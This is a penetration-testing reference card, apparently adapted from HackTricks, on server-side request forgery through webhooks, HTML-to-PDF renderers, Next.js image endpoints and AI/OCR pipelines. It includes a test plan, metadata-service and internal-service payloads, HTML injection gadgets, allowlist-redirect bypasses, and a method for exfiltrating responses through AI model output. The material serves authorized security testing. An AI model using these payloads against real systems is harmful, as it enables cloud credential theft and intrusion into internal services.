# SSRF Vulnerable Platforms & Features

`pentesting-web/ssrf-server-side-request-forgery/ssrf-vulnerable-platforms.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/ssrf-vulnerable-platforms.md)

> Catalogue of app features that reliably turn blind SSRF into a useful pivot - webhooks, HTML-to-PDF/headless renderers, importers/image proxies/_next/image, AI/OCR pipelines - plus internal-platform canaries and blind-to-readable upgrade tricks.

## Fire when you see (fingerprints)
- User-registerable callback/webhook URL that the server fetches later (SaaS dashboards, Git services, on-call, crawlers, automation)
- HTML-to-PDF / screenshot / preview-card / headless-browser render features (invoice, receipt, report export, print-to-PDF)
- Remote-content fetchers: repo import/mirror, avatar-from-URL, image fetch/resize/optimize, link preview/unfurl, feed readers, markdown previewers
- Next.js _next/image endpoint (?url=&w=&q=) and Server Actions
- AI/OCR/image-generation pipelines that fetch a URL then pass bytes downstream
- Fields controlling fetched-byte handling: mime_type, content_type, file_type, parser, mode, format


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a catalogue feature exists — user-registerable webhook, HTML-to-PDF/screenshot/headless render, repo/avatar/image importer or resizer, Next.js `_next/image?url=`, AI/OCR pipeline, or a fetched-byte-handling field (`mime_type`,`content_type`,`parser`,`mode`,`format`); point at it · *expect:* a feature that fetches a URL server-side · *→* pass: P1 · fail: stop.
- [P0.2] controlled OOB (Interactsh/Collaborator/webhook.site); controlled account; proxy on; baseline the feature fetching your OOB URL.

**P1 · Surface mapping**
- [P1.1] catalogue each fetch feature and its controllable knobs: webhook method/headers/body; renderer asset tags (`<img>/<link>/<iframe>/<script>`); `_next/image` url/w/q; byte-handling fields (mime_type/content_type/parser/mode/format). One line each.
- [P1.2] derive internal hostnames from DNS/certs/ELB/error strings (jira, jenkins, grafana, solr, consul, redis, gitlab, argo, vault, kibana) → the canary target list.

**P2 · Detection probes**
- [P2.1] *do:* fire OAST per feature, and on a hit classify the fetch origin by callback source IP/ASN (or by reading the code) · *expect:* an outbound hit; target backend = real SSRF, third-party provider = limited (no localhost/RFC1918/metadata), browser = not SSRF · *→* pass: P3 (backend) · fail: reclassify.
- [P2.2] *do:* renderer blind gadget — embed an asset URL (`<img>/<link>/<iframe>/<script>`) pointing at an internal service inside the HTML/PDF/CSS input · *expect:* an OAST hit from the renderer even though unreflected · *→* pass: P3.
- [P2.3] *do:* force a backend error — DNS failure / TLS error / `401` from metadata / scheme-parse error · *expect:* the distinctive error string proves backend reach · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic one-variable confirm — a known-open internal canary vs an external control, URL the only changed variable · *expect:* a differential (error / latency / OAST) proving the backend reaches internal space · *→* pass: P4.

**P4 · Exploitation ladder** (floor: non-destructive internal reachability only)
- [P4.1] *do:* spray platform canaries at the derived internal hosts — Docker `:2375/version`, Consul `:8500/v1/status/leader`, Solr `/solr/admin/info/system`, ES `:9200/_cat/health`, Jenkins/Jira/Confluence/GitLab/Go-pprof (use the canaries in Payloads) · *expect:* a service-specific 200/banner · stop at reachability.
- [P4.2] *do:* widen a webhook — custom headers / non-GET / raw body toward an internal API or metadata · *expect:* internal response / metadata 200 · floor: non-destructive, no state change.
- [P4.3] *do:* blind→readable upgrade — point the URL at a harmless text endpoint (`https://icanhazip.com`) and force `mime_type=text/plain` so the response renders in the generated image/OCR/PDF/LLM output (AI pattern: fetched bytes → model → output echoed back = exfil channel); then swap to ONE internal/metadata read · *expect:* fetched content visible in the output · floor: one redacted record, stop.

**P5 · Escalation & chaining**
- [P5.1] *do:* cloud metadata via the feature — GCP `Metadata-Flavor: Google`, AWS IMDSv2 `PUT /latest/api/token` → one token · floor: one redacted cred as proof, no lateral use, stop.
- [P5.2] single-allowlist-then-redirect bypass — `allowed.example/redirect?u=http://169.254.169.254/…`, or `_next/image` via an open redirect on an allowed domain (ref url-format-bypass.md for host representations). Pivot: a one-time allowlist check + follow-redirect.
- [P5.3] chains — cloud-ssrf.md (metadata), README.md (gopher / HTML-to-PDF gadgets), debug-and-admin-endpoints.md (Envoy/Prometheus/Consul admin). Pivot condition named per target.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: OAST logs with the callback source IP proving backend origin + canary req/resp + the readable-upgrade output + raw req/resp + screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (blind-DNS-only vs internal-read vs metadata-cred) — a provider-side callback is not target SSRF.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (SSRF filter, provider-side origin, allowlist held) + evidence ref to this card's `## Live results` and engagement memory — refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OAST callback arriving from the TARGET backend's egress IP/ASN (not the browser, not a third-party provider) fired by the catalogue feature (webhook / HTML-to-PDF or headless renderer / importer-resizer / `_next/image` / AI-OCR pipeline) — blind still confirmed; internal reach is confirmed by a one-variable differential (a known-open internal canary vs an external control) producing a service-specific banner/error/latency only the backend could return. Fetch-origin classification is the gate: target backend = real SSRF; third-party provider = limited (no localhost/RFC1918/metadata); browser = not SSRF.
- **Success shapes:** OAST hit from the backend (incl. the renderer blind gadget — `<img>/<link>/<iframe>/<script>` asset URL inside the HTML/PDF/CSS fires even unreflected); platform-canary 200/banner (Docker `:2375/version`, Consul `:8500/v1/status/leader`, Solr `/solr/admin/info/system`, ES `:9200/_cat/health`, Jenkins/Jira/Confluence/GitLab/Go-pprof); backend-reach error strings (DNS failure / TLS error / `401` from metadata / scheme-parse error); blind→readable — point at `https://icanhazip.com` and force `mime_type=text/plain` so the fetched bytes render in the generated image/OCR/PDF/LLM output; metadata via a widened webhook (GCP `Metadata-Flavor: Google`, AWS IMDSv2 `PUT /latest/api/token`); single-allowlist-then-redirect (`allowed.example/redirect?u=http://169.254.169.254/…`, `_next/image` via an open redirect on an allowed domain). A provider-side callback is NOT target SSRF.
- **Benign proof (floor):** one OAST token OR one canary banner then STOP; the readable-upgrade = one redacted line; at most ONE redacted metadata/cred if reached — no enumeration, no lateral use; non-destructive internal reachability only, no webhook state-change.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: blind DNS-only callback = Medium; internal service reached with a meaningful response = High; cloud metadata / internal admin reached + privileged data returned = Critical. A fingerprint/version match (e.g. a vulnerable Next.js build) with no on-target reach is `unreached`, not a severity.
- **Fallback:** clean deterministic oracle (unique-token OAST from the backend egress IP + the canary/error differential; the readable-upgrade output).

**Dedup:** per-input · key = each fetch feature/sink (host + route-template + the URL parameter / byte-handling field) reaching a restricted address is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm an outbound request exists via OAST (Interactsh / Burp Collaborator / webhook.site)
- Identify fetch origin: target backend (real SSRF) vs third-party provider (originates from provider, can't reach target localhost/RFC1918/metadata) vs browser (not SSRF) - compare source IP/ASN of callback to target infra, or read the code
- Probe webhook with custom headers / non-GET methods / raw body to widen impact
- For PDF/HTML renderers: embed asset URLs (img/link/iframe/script) pointing at internal services; even unreflected it's a blind gadget confirmable via OAST
- Error strings prove backend reach: DNS failures, TLS errors, 401 from metadata, scheme-parsing errors


## Exploitation
- Webhook workers commonly reach RFC1918/localhost/link-local metadata unless explicit SSRF protection; control of method/headers/body enables GCP metadata (Metadata-Flavor: Google), AWS IMDSv2 (PUT /latest/api/token), internal APIs trusting the platform
- Headless Chromium renderers execute JavaScript (more powerful than curl fetchers); asset URLs inside uploaded HTML/CSS suffice
- Next.js _next/image blind SSRF when remotePatterns too broad or allowed domain has open redirect; Server Actions full-read SSRF via crafted request + server-side redirect (fixed 14.1.1)
- Spray platform-specific canaries (Confluence/Jira/Jenkins/Solr/GitLab) rather than probing random ports


## Escalation
- Blind -> readable: point URL at harmless text endpoint (https://icanhazip.com), force downstream to treat response as text (mime_type=text/plain), read it rendered in generated image/OCR/preview/LLM output/PDF
- AI pattern: fetch attacker URL -> base64/attach -> send to model with attacker type metadata -> model output rendered back = response exfiltration
- Single-allowlist-then-follow-redirect: allowed.example/redirect?u=http://169.254.169.254/... bypasses one-time check
- Blind DNS-only SSRF still proves internal app/cloud-metadata reach -> credential theft / internal admin plane
- Pivot to cloud-ssrf.md (metadata) and url-format-bypass.md (allowlist bypass)


## Bypasses
- Open redirect on an allowlisted domain to reach internal/metadata
- Host header trust / internal rewrite step
- Resource assumed safe because it's an image/PDF/OpenGraph preview
- Alternative host representations for allowlists (see url-format-bypass.md)


## Payloads
```
http://127.0.0.1:2375/version (Docker) ; http://127.0.0.1:8500/v1/status/leader (Consul) ; http://127.0.0.1:8983/solr/admin/info/system ; http://127.0.0.1:9200/_cat/health
http://169.254.169.254/latest/meta-data/ ; http://metadata.google.internal/computeMetadata/v1/ ; http://169.254.170.2/v2/metadata
<img src="http://127.0.0.1:2375/version"> ; <iframe src="http://169.254.169.254/latest/meta-data/"> ; <script>fetch('http://127.0.0.1:8080/')</script>
/_next/image?url=https://allowed.example/redirect?u=http://169.254.169.254/latest/meta-data/&w=256&q=75
/rest/sharelinks/1.0/link?url=https://SSRF_CANARY/ (Confluence) ; /plugins/servlet/gadgets/makeRequest?url=https://SSRF_CANARY:443@example.com (Jira)
/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.github.config.GitHubTokenCredentialsCreator/createTokenByPassword?apiUrl=http://SSRF_CANARY/%23&login=a&password=b (Jenkins)
/search?q=Apple&shards=http://SSRF_CANARY/solr/collection/config%23&stream.body={...} (Solr) ; /scrape?target=redis://127.0.0.1:7001&check-keys=* (GitLab redis exporter)
Go pprof: http://127.0.0.1:6060/debug/pprof/cmdline , /debug/pprof/goroutine?debug=1 , /debug/pprof/heap
```


## Tools
- Burp Collaborator / Interactsh / webhook.site (OAST)
- Gotenberg / wkhtmltopdf / Chromium wrappers (renderer targets)


## Notes
- Internal host naming to derive from DNS/certs/ELB/errors: jira, jenkins, grafana, solr, consul, redis, gitlab, argo, vault, kibana
- Evergreen internal targets: Docker (/containers/json,/services,/secrets), Consul (/v1/status/leader), Elasticsearch (/_cluster/health,/_cat/indices), Solr, Jenkins (/login,/script), Prometheus/exporters
- Workflow: confirm OAST -> identify fetch origin -> derive internal hostnames -> spray canaries -> fuzz downstream interpretation fields -> pivot
- Recent advisories: Grafana OnCall CVE-2024-5526, Gogs, Soft Serve, Firecrawl webhook SSRF; Next.js GHSA-fr5h-rqp8-mj6g
- Floor: non-destructive internal reachability only, no aggressive metadata/lateral movement


## Related
- README.md (SSRF basics, gopher, HTML-to-PDF gadgets)
- cloud-ssrf.md (cloud metadata endpoints)
- url-format-bypass.md (parser/allowlist bypass)
- ../../network-services-pentesting/pentesting-web/debug-and-admin-endpoints.md (Envoy/Prometheus/Consul admin)
